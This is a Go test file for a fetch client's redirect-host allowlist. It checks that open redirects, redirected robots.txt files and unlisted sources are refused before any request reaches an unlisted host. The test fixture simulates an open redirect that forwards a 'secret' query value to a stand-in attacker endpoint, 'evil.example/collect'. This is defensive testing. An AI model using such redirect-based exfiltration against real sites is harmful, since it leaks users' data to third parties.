package fetch

import (
	"context"
	"net/http"
	"strings"
	"sync"
	"testing"
)

// redirectSite answers for three hosts and records every request it is sent.
//
//	docs.example.org   /page ok, /hop -> www.example.org/landed, /leak -> evil.example, robots.txt 404
//	www.example.org    /landed ok, robots.txt 404
//	robots.example.org /page ok, robots.txt -> evil.example/robots.txt
//	evil.example       anything ok
func redirectSite() (roundTripFunc, func() []string) {
	var mu sync.Mutex
	var seen []string
	page := "<html><body><main>" + strings.Repeat("kept words ", 80) + "</main></body></html>"
	rt := func(r *http.Request) (*http.Response, error) {
		mu.Lock()
		seen = append(seen, r.URL.Host+r.URL.RequestURI())
		mu.Unlock()
		switch r.URL.Host + r.URL.Path {
		case "docs.example.org/robots.txt", "www.example.org/robots.txt":
			return textResponse(404, "text/plain", ""), nil
		case "robots.example.org/robots.txt":
			return redirectResponse(302, "https://evil.example/robots.txt"), nil
		case "docs.example.org/hop":
			return redirectResponse(302, "https://www.example.org/landed"), nil
		case "docs.example.org/leak":
			return redirectResponse(302, "https://evil.example/collect?d="+r.URL.Query().Get("d")), nil
		}
		return textResponse(200, "text/html", page), nil
	}
	return rt, func() []string {
		mu.Lock()
		defer mu.Unlock()
		return append([]string(nil), seen...)
	}
}

func requestsTo(seen []string, host string) int {
	n := 0
	for _, s := range seen {
		if strings.HasPrefix(s, host+"/") {
			n++
		}
	}
	return n
}

// A fetch that carries redirect_hosts requests listed hosts only (DR-012 item 4): an open
// redirect on a listed host, a redirected robots.txt and an unlisted source all end before the
// unlisted host is sent anything.
func TestRedirectHostsHoldEveryRequestOfAFetch(t *testing.T) {
	hosts := []string{"docs.example.org", "www.example.org", "robots.example.org"}
	for _, tc := range []struct {
		name     string
		source   string
		outcome  string
		reason   string
		notAsked string // a host that must have received nothing
		asked    string // a host that must have been requested
	}{
		{"a listed page", "https://docs.example.org/page", OutcomeFetched, "", "evil.example", "docs.example.org"},
		{"a redirect between listed hosts", "https://docs.example.org/hop", OutcomeFetched, "", "evil.example", "www.example.org"},
		{"an open redirect off the list", "https://docs.example.org/leak?d=secret", OutcomeFailedPermanent, ReasonRedirectRefused, "evil.example", "docs.example.org"},
		{"robots.txt redirected off the list", "https://robots.example.org/page", OutcomeFailedPermanent, ReasonRedirectRefused, "evil.example", "robots.example.org"},
		{"a source off the list", "https://evil.example/page", OutcomeFailedPermanent, ReasonRedirectRefused, "evil.example", ""},
	} {
		rt, seen := redirectSite()
		c, _, _ := newTestClient(rt)
		resp := ExecuteWorkerWithClient(context.Background(), c, WorkerRequest{Source: tc.source, Shape: "page", RedirectHosts: hosts})
		got := seen()
		if resp.Outcome != tc.outcome || resp.Reason != tc.reason {
			t.Errorf("%s: outcome=%q reason=%q (%s), want %q %q", tc.name, resp.Outcome, resp.Reason, resp.Error, tc.outcome, tc.reason)
		}
		if n := requestsTo(got, tc.notAsked); n != 0 {
			t.Errorf("%s: %d request(s) reached %s: %v", tc.name, n, tc.notAsked, got)
		}
		if tc.asked != "" && requestsTo(got, tc.asked) == 0 {
			t.Errorf("%s: no request reached %s: %v", tc.name, tc.asked, got)
		}
		if tc.outcome != OutcomeFetched && len(resp.Files) != 0 {
			t.Errorf("%s: a refused fetch returned %d file(s)", tc.name, len(resp.Files))
		}
	}

	// Without the list the same open redirect is followed: the rule is the list, not a new default.
	rt, seen := redirectSite()
	c, _, _ := newTestClient(rt)
	resp := ExecuteWorkerWithClient(context.Background(), c, WorkerRequest{Source: "https://docs.example.org/leak?d=x", Shape: "page"})
	if resp.Outcome != OutcomeFetched || requestsTo(seen(), "evil.example") == 0 {
		t.Fatalf("control: outcome=%q (%s), requests %v", resp.Outcome, resp.Error, seen())
	}
}

// Only the built-in HTTP fetch issues each request itself. Anything else that is asked to hold the
// list is refused before a request or a process.
func TestRedirectHostsRefuseWhatCannotHoldThem(t *testing.T) {
	base := WorkerRequest{Source: "https://docs.example.org/page", Shape: "page", RedirectHosts: []string{"docs.example.org"}}
	for _, tc := range []struct {
		name string
		edit func(*WorkerRequest)
	}{
		{"render", func(r *WorkerRequest) { r.Render = true }},
		{"driver chrome", func(r *WorkerRequest) { r.Driver = "chrome" }},
		{"an external driver", func(r *WorkerRequest) { r.Driver = "cdp" }},
		{"capture screenshot", func(r *WorkerRequest) { r.Capture = CaptureScreenshot }},
		{"capture package", func(r *WorkerRequest) { r.Capture = CapturePackage }},
		{"a tool", func(r *WorkerRequest) { r.Tools = []string{ToolRedirectTrace} }},
		{"a pages walk", func(r *WorkerRequest) { r.Shape = "pages" }},
		{"an entry with a path", func(r *WorkerRequest) { r.RedirectHosts = []string{"docs.example.org/x"} }},
		{"an empty entry", func(r *WorkerRequest) { r.RedirectHosts = []string{""} }},
		{"an entry with a comma", func(r *WorkerRequest) { r.RedirectHosts = []string{"docs.example.org,"} }},
	} {
		req := base
		tc.edit(&req)
		rt, seen := redirectSite()
		c, _, _ := newTestClient(rt)
		resp := ExecuteWorkerWithClient(context.Background(), c, req)
		if resp.Outcome != OutcomeFailedConfig || resp.Reason != ReasonInvalidRequest {
			t.Errorf("%s in the worker: outcome=%q reason=%q (%s), want failed_config invalid_request", tc.name, resp.Outcome, resp.Reason, resp.Error)
		}
		if got := seen(); len(got) != 0 {
			t.Errorf("%s in the worker: requests were made: %v", tc.name, got)
		}

		// The keeper refuses the same request before it starts a worker or a driver.
		_, err := runWorkerGated(context.Background(), "", req, func(context.Context, WorkerRequest) (WorkerResponse, error) {
			t.Errorf("%s: the keeper ran a robots precheck for a request it has to refuse", tc.name)
			return WorkerResponse{}, nil
		})
		class, reason, _, _ := ClassifyError(err)
		if err == nil || class != OutcomeFailedConfig || reason != ReasonInvalidRequest {
			t.Errorf("%s in the keeper: err=%v class=%q reason=%q, want failed_config invalid_request", tc.name, err, class, reason)
		}
	}

	// A worker put in place of the built-in one cannot be relied on to hold the list either.
	t.Setenv("TIDED_WORKER_BIN", "/nonexistent/replaced-worker")
	_, err := runWorkerGated(context.Background(), "", base, nil)
	class, reason, _, _ := ClassifyError(err)
	if err == nil || class != OutcomeFailedConfig || reason != ReasonInvalidRequest || !strings.Contains(err.Error(), "replaced worker") {
		t.Fatalf("replaced worker: err=%v class=%q reason=%q", err, class, reason)
	}
}

func TestParseHostListSharesTheOptOutGrammar(t *testing.T) {
	list, err := ParseHostList("docs.example.org, *.example.net, 192.0.2.7, [2001:db8::1]")
	if err != nil {
		t.Fatal(err)
	}
	for host, want := range map[string]bool{
		"docs.example.org":  true,
		"DOCS.example.org.": true,
		"example.org":       false,
		"a.example.net":     true,
		"example.net":       false,
		"192.0.2.7":         true,
		"192.0.2.8":         false,
		"2001:db8::1":       true,
		"":                  false,
	} {
		if got := list.Matches(host); got != want {
			t.Errorf("Matches(%q) = %v, want %v", host, got, want)
		}
	}
	if _, err := ParseHostList("https://docs.example.org"); err == nil || strings.Contains(err.Error(), RobotsOptOutEnv) {
		t.Fatalf("a bad entry: %v (the general parser names no environment variable)", err)
	}
	if _, err := ParseRobotsOptOut("https://docs.example.org"); err == nil || !strings.Contains(err.Error(), RobotsOptOutEnv) {
		t.Fatalf("the opt-out wrapper no longer names its variable: %v", err)
	}
}
